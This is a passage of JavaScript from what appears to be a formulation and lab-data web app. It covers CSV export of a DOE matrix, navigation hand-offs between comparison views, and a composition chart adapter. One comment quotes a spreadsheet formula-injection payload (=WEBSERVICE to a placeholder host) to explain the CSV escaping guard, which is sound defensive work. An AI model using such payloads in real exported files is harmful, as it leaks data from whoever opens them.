    if (typeof handleGeminiSearch === 'function') handleGeminiSearch();
  }));
}

// ---- Export: DOE factor matrix (formulas as rows, ingredients as columns) ----
function exportDOEMatrix() {
  if (typeof flExportAllowed === 'function' && !flExportAllowed('bulk', 'a DOE matrix of a formula comparison', { records: _faExportRecs('compare'), format: 'CSV' })) return;   // what members can take out (0114); EX1
  const forms = _fCompareIds.map(id => db.formulations.find(f => f.id === id)).filter(Boolean);
  if (forms.length < 2) return;
  const allIngIds = [...new Set(forms.flatMap(f => (f.composition||[]).map(c => c.ingredientId)))].filter(Boolean);
  const allIngs   = allIngIds.map(id => db.ingredients.find(i => i.id === id)).filter(Boolean);
  const allCfNames = [...new Set(forms.flatMap(f => (f.customFields||[]).map(cf => cf.name)))];
  // Use the shared csvCell helper — RFC 4180 quoting PLUS the formula-injection
  // guard. Quoting alone does not protect: Excel strips the quotes and then
  // evaluates, so a name of =WEBSERVICE("http://x/?d="&A1) exfiltrates the
  // neighbouring row the moment the file is opened. Fallback mirrors csvCell for
  // the case where utils.js has not loaded.
  const q = (typeof csvCell === 'function') ? csvCell : (v => { let t = String(v == null ? '' : v); if (/^[=+\-@\t\r\n]/.test(t)) t = "'" + t; return /[",\n\r]/.test(t) ? '"' + t.replace(/"/g, '""') + '"' : t; });
  // Header: Run, Formula, Version, Status, [custom fields], [ingredient names]
  // Amounts are as entered, so name the unit: in the header when every formula
  // uses the same one for that ingredient, otherwise in each cell.
  const unitsOf = ing => new Set(forms.map(f => ((f.composition||[]).find(c=>c.ingredientId===ing.id)||{}).unit).filter(Boolean));
  const oneUnit = new Map(allIngs.map(ing => { const u = unitsOf(ing); return [ing.id, u.size === 1 ? [...u][0] : null]; }));
  const header = ['Run','Formula','Version','Status', ...allCfNames, ...allIngs.map(i => i.name + (oneUnit.get(i.id) ? ` (${oneUnit.get(i.id)})` : ''))];
  const rows = [header.map(q).join(',')];
  forms.forEach((f, i) => {
    const cfVals = allCfNames.map(name => { const cf=(f.customFields||[]).find(c=>c.name===name); return cf?.value||''; });
    const ingVals = allIngs.map(ing => { const c=(f.composition||[]).find(c=>c.ingredientId===ing.id); if (c==null) return ''; return oneUnit.get(ing.id) ? c.amount : `${c.amount}${c.unit ? ' ' + c.unit : ''}`; });
    rows.push([i+1, f.name, f.version||'', f.status||'', ...cfVals, ...ingVals].map(q).join(','));
  });
  // UTF-8 BOM so Excel (esp. macOS) reads non-ASCII glyphs correctly; CRLF per RFC 4180.
  const blob = new Blob(['﻿' + flTakeCsvMark() + rows.join('\r\n')], { type: 'text/csv;charset=utf-8;' });
  const a = document.createElement('a'); a.href = URL.createObjectURL(blob);
  a.download = `doe-matrix-${flTodayIso()}.csv`; a.click();
}

// ---- Next step: compare the SAME formulas by test RESULTS ----
// The Compare tab lines formulas up by composition/recipe; the natural
// follow-up is "…and how do they differ in performance?". Carry the same
// selection into the Test Compare workspace (formulations grain — each
// formula's tests roll up).
//
// The Test Compare workspace only LISTS formulas that actually have test
// results (its item list is built from test results grouped by formula), so a
// selected formula with no tests yet is dropped there. That's correct behaviour
// for a results comparison, but silent — so we detect it here and toast which
// formulas won't carry over and why, instead of the user just seeing 2 of 3.
function compareOpenResults() {
  if (_fCompareIds.length < 2) return;
  if (typeof openTestCompareWith !== 'function') return;

  // Formula ids that have at least one test result (rolled up via their samples).
  const withResults = new Set();
  (db.testResults || []).forEach(t => {
    const s = (db.samples || []).find(x => x.id === t.sampleId);
    if (s && s.formulationId) withResults.add(s.formulationId);
  });
  const dropped = _fCompareIds.filter(id => !withResults.has(id));
  const kept = _fCompareIds.filter(id => withResults.has(id));

  if (dropped.length && typeof toast === 'function') {
    const names = dropped.map(id => (db.formulations.find(f => f.id === id) || {}).name || id);
    if (kept.length < 2) {
      toast(kept.length === 0
        ? flMsg('ui.fma.no_results_any', null, "None of these formulas have test results yet — nothing to compare by results.")
        : flMsg('ui.fma.only_1_results', { n: _fCompareIds.length, names: names.join(', ') }, "Only 1 of {{n}} formulas has test results — need at least 2 to compare. ({{names}}: no results yet.)"));
      return;
    }
    toast(flMsg('ui.fma.carried_results', { k: kept.length, n: _fCompareIds.length, names: names.join(', ') }, "{{k}} of {{n}} formulas carried to Compare Results. ({{names}}: no test results yet.)"));
  }

  openTestCompareWith('formulations', [..._fCompareIds]);
}

// ---- Open Formula Compare from another view (build 28y) ----
// Stability and Compare Results show how formulas BEHAVE; this is the step back
// to what they're MADE of. Seeds the Formulas analysis panel on the Compare tab
// BEFORE navigating (renderFormulations reopens it from _fAnalysisOpen), so the
// first render already shows the comparison; Back returns to the caller.
// `fids` may repeat or hold stale ids (a batch/sample roll-up), so dedupe first.
// One formula has nothing to compare: say so and offer its recipe instead.
function openFormulaCompareWith(fids) {
  const known = new Set((db.formulations || []).map(f => f.id));
  const ids = [...new Set((fids || []).filter(id => known.has(id)))];
  if (!ids.length) { if (typeof toast === 'function') toast(flMsg('ui.fma.pick2_recipes', null, "Pick at least 2 formulas to compare recipes.")); return; }
  if (ids.length < 2) {
    const f = db.formulations.find(x => x.id === ids[0]);
    const go = () => navigate('formulation-detail', { id: f.id, tab: 'composition' });
    if (typeof confirmDataAction !== 'function') { go(); return; }
    confirmDataAction({
      title: flMsg('ui.fma.need2_title', null, "Recipes need 2 or more formulas"),
      message: flMsg('ui.fma.need2_msg', { p: '<strong>' + esc(f.name || f.uid || '') + '</strong>' }, "Formula Compare puts recipes side by side, and these picks all come from one formula: {{p}}."),
      confirmLabel: flMsg('ui.fma.open_recipe', null, "Open its recipe"),
      cancelLabel: flMsg('ui.fma.stay_here', null, "Stay here"),
      onConfirm: go,
    });
    return;
  }
  _fCompareIds = ids;
  if (typeof _persistLastCompareIds === 'function') _persistLastCompareIds();
  _fAnalysisTab = 'compare';
  _fAnalysisOpen = true;
  _fAnalysisScope = 'selected';
  _fComparePillsAutoApplied = false;
  // Back returns to the view this came from (router goBack pops history when
  // the tag is set), instead of just closing the panel on the Formulas list.
  window._fAnalysisFromOverlay = true;
  navigate('formulations');
}

// ---- Open the whole selection in Stability & Trends (A) ----
// The per-formula "Stability view" pivot on the detail page carries a single
// id; from Compare the user has a set, so carry all of them. Formulation
// level; the user picks the parameter over there. Mirrors _formulaOpenInStability.
//
// Stability only plots a formula with 2+ dated test reports (it needs a trend).
// This used to navigate first and toast about the dropped ones afterwards; the
// shared guard (stabOpenWithCheck, stability.js) now asks BEFORE leaving, same
// as Compare Results' hand-off.
function compareOpenInStability() {
  if (_fCompareIds.length < 2) return;
  const go = (ids) => {
    if (typeof _stabSeedFormulation === 'function') _stabSeedFormulation(ids);
    navigate('stability');
  };
  if (typeof stabOpenWithCheck === 'function') stabOpenWithCheck([..._fCompareIds], 'formulation', go); else go([..._fCompareIds]);
}

// ---- Send to DOE Matrix ----
function compareSendToAssembler() {
  // sync-exempt: writes db.assembler (device-local analysis view state, not a synced entity).
  if (_fCompareIds.length === 0) return;
  // Make sure the assembler state exists before mutating it (first
  // visit to DOE Matrix is initialized lazily via asmInit).
  if (typeof asmInit === 'function') asmInit();
  else if (!db.assembler) db.assembler = {};
  db.assembler.filterFormulationIds = [..._fCompareIds];
  // Force formulation grain — the user just picked N formulas in
  // Compare and expects to see THOSE rows in the matrix. Default
  // assembler grain is 'sample', so without this the matrix would
  // show samples-of-the-picked-formulas (and an empty table if
  // those formulas have no samples). Saving the grain here, not
  // just the filter, is what makes the handoff actually land on
  // a populated table.
  db.assembler.rowGrain = 'formulation';
  db.assembler.matrixTab = 'analyze';   // these rows, not the Generate side it may have been left on
  saveDB();
  navigate('doe-matrix');
}

// ============================================================
// Viz panel — third viz engine host (after Compare + Stability).
// Mounts below the comparison table in the Formulations > Analyze >
// Compare tab. Adapter only needs the simple accessors (getItems,
// getParams, getCell, onRefreshRequest) — Formulations don't have
// time-series, replicates, specs, or pass/fail, so the viz panel ships
// with the stock plots that work on a single value per (item, param):
// bar, heatmap, radar, parallel coords, scatter matrix, z-score, histogram.
// ============================================================

function _fCompareBuildAdapter() {
  // Snapshot the currently-selected formulations.
  const forms = _fCompareIds
    .map(id => db.formulations.find(f => f.id === id))
    .filter(Boolean);

  // The chart plots COMPOSITION only, as effective wt% (sub-formulas flattened,
  // normalised to 100 — _faEffectiveIngPctMap), whatever units the recipes were
  // entered in (build 29l). The counts (Ingredients / Steps / Samples / Batches)
  // used to share the axis with the percentages: 1–7 next to 70, under a bare
  // "Value" label. They stay in the table above.
  const pctOf = new Map(forms.map(f => [f.id, (typeof _faEffectiveIngPctMap === 'function') ? _faEffectiveIngPctMap(f) : new Map()]));
  const allIngIds = [...new Set(forms.flatMap(f => [...pctOf.get(f.id).keys()]))].filter(Boolean);
  const allIngs = allIngIds
    .map(id => db.ingredients.find(i => i.id === id))
    .filter(Boolean)
    .sort((a, b) => String(a.name||'').localeCompare(String(b.name||''), undefined, { sensitivity: 'base' }));
  const pctFor = (fid, ingId) => pctOf.get(fid).get(ingId) || 0;
  // An ingredient "differs" when its wt% is not the same in every formula
  // (absent counts as 0). Diff Only (the table's toggle) applies to the chart too.
  const differs = ing => { const v = forms.map(f => pctFor(f.id, ing.id)); return Math.max(...v) - Math.min(...v) > 0.01; };
  const plotIngs = _fCompareDiffOnly ? allIngs.filter(differs) : allIngs;
  const paramNames = plotIngs.map(i => i.name);
  const ingByName  = Object.fromEntries(allIngs.map(i => [i.name, i]));

  // Stacked 100% bar, one per formula: the chart formulators read to compare
  // recipes. With Diff Only, ingredients that are the same everywhere merge into
  // one grey "Same in all" segment, so each bar still sums to 100% and only
  // the differences carry colour.
  const compositionPlot = {
    id: 'composition', label: flMsg('ui.rpt.sec_composition', null, "Composition"), lead: true, usesBarSort: true,
    render: (items, _params, _grid, wrap) => {
      const H = vizEngine.helpers;
      const ctx = H.mountCanvas(wrap, { minHeight: Math.max(220, 110 + items.length * 52) + 'px' });
      const same = _fCompareDiffOnly ? allIngs.filter(i => !differs(i)) : [];
      // Segments follow the chart's Sort (Amount / Difference / A–Z), like Grouped bar.
      const kept = allIngs.filter(i => !same.includes(i));
      const order = H.barOrder(kept.map(i => i.name), k => items.map(it => pctFor(it.id, kept[k].id)));
      const shown = order.map(k => kept[k]);
      const datasets = shown.map((ing, k) => ({
        label: ing.name,
        data: items.map(it => pctFor(it.id, ing.id)),
        backgroundColor: H.alpha(H.color(k), 0.85), borderColor: '#fff', borderWidth: 1,
      }));
      if (same.length) datasets.push({
        label: `Same in all (${same.length})`,
        data: items.map(it => same.reduce((t, i) => t + pctFor(it.id, i.id), 0)),
        backgroundColor: '#e2e8f0', borderColor: '#fff', borderWidth: 1,
      });
      const opts = H.chartBase('wt%', null);
      opts.indexAxis = 'y';
      opts.scales.x = { ...opts.scales.x, type: 'linear', stacked: true, min: 0, max: 100 };
      opts.scales.y = { ...opts.scales.y, type: 'category', stacked: true, grid: { display: false } };
      opts.plugins.tooltip = { mode: 'nearest', intersect: true, callbacks: { label: c => `${c.dataset.label}: ${+c.parsed.x.toFixed(2)} wt%` } };
      // The wt% inside each segment wide enough to hold it.
      const segLabels = { id: 'fcSegLabels', afterDatasetsDraw(ch) {
        const g = ch.ctx; g.save(); g.font = '600 10px sans-serif'; g.textAlign = 'center'; g.textBaseline = 'middle';
        ch.data.datasets.forEach((ds, di) => ch.getDatasetMeta(di).data.forEach((bar, bi) => {
          const v = ds.data[bi]; if (!(v > 0)) return;
          const w = Math.abs(bar.x - bar.base), t = String(+v.toFixed(1));
          if (w < g.measureText(t).width + 8) return;
          g.fillStyle = String(H.textColorFor(ds.backgroundColor)).replace(' !important', '');
          g.fillText(t, (bar.x + bar.base) / 2, bar.y);
        }));
        g.restore();
      } };
      H.trackChart(new H.Chart(ctx, { type: 'bar', data: { labels: items.map(it => it.label), datasets }, options: opts, plugins: [segLabels] }));
    },
  };

  return {
    stateKey:  'formulations-compare',
    modeLabel: 'Formulas',
    modeColor: '#7c3aed',
    itemNoun:  'formulas',
    minItems:  2,

    // The CB-safe palette is an app-wide choice now (Preferences → Appearance → Colors,
    // 2026-10-09); the ⏿ CB-safe button that rode in this header is gone.

    // Stock plots that don't need replicates / spec / pass-fail / time-series.
    plots: ['bar', 'heatmap', 'radar', 'parallel', 'scatterMx', 'zscore', 'histogram'],
    customPlots: [compositionPlot],
    preferPlot: { id: 'composition', v: 1 },   // one-time switch off the old Grouped-bar default
    valueLabel: 'wt%', paramLabel: flMsg('ui.col.ingredient', null, "Ingredient"), itemLabel: flMsg('ui.fma.item_formula', null, "Formula"),
    // Every category is wt%, so Amount is meaningful and Difference is plain wt%;
    // an ingredient a formula doesn't contain counts as 0 wt%.
    barSorts: ['amount', 'diff', 'az'], diffMode: 'absolute', missingIsZero: true,
    horizontalWhenLong: true,   // ingredient names are long: horizontal Grouped bar

    getItems: () => forms.map(f => ({
      id:     f.id,
      label:  f.name,
      sub1:   f.version ? `v${f.version}` : '',
      sub2:   (db.projects.find(p => p.id === f.projectId)?.name) || '',
      status: f.status || '',
    })),

    // Filter against _fCompareHiddenCols so unchecking a column in the
    // Columns picker actually removes that param from the plot — not
    // just from the table.
    getParams: () => paramNames.filter(p => !_fCompareHiddenCols.has(p)),

    getCell: (item, paramName) => {
      const f = forms.find(x => x.id === item.id);
      const ing = ingByName[paramName];
      if (!f || !ing) return { html: '—', compareKey: null };
      if (!pctOf.get(f.id).has(ing.id)) return { html: '<span style="color:var(--dk-dim, #d1d5db)">—</span>', compareKey: null };
      const n = pctFor(f.id, ing.id);
      return {
        html:       `<span style="font-weight:600;color:var(--primary)">${n}</span> <span translate="no" style="font-size:11px;color:var(--dk-faint, #94a3b8)">wt%</span>`,
        compareKey: n, value: n, unit: 'wt%',
      };
    },

    onRefreshRequest: () => _renderAnalysisTab('compare'),
  };
}

function _fCompareMountViz() {
  if (typeof vizEngine === 'undefined' || !vizEngine.mount) return;
  const slot = document.getElementById('formulations-compare-viz-mount');
  if (!slot) return;
  // Only mount when we have enough items — otherwise just clear the slot
  // (the table itself is already showing its "select 2+ formulas" hint).
  if (_fCompareIds.length < 2) { slot.innerHTML = ''; return; }
  vizEngine.mount(slot, _fCompareBuildAdapter());
}
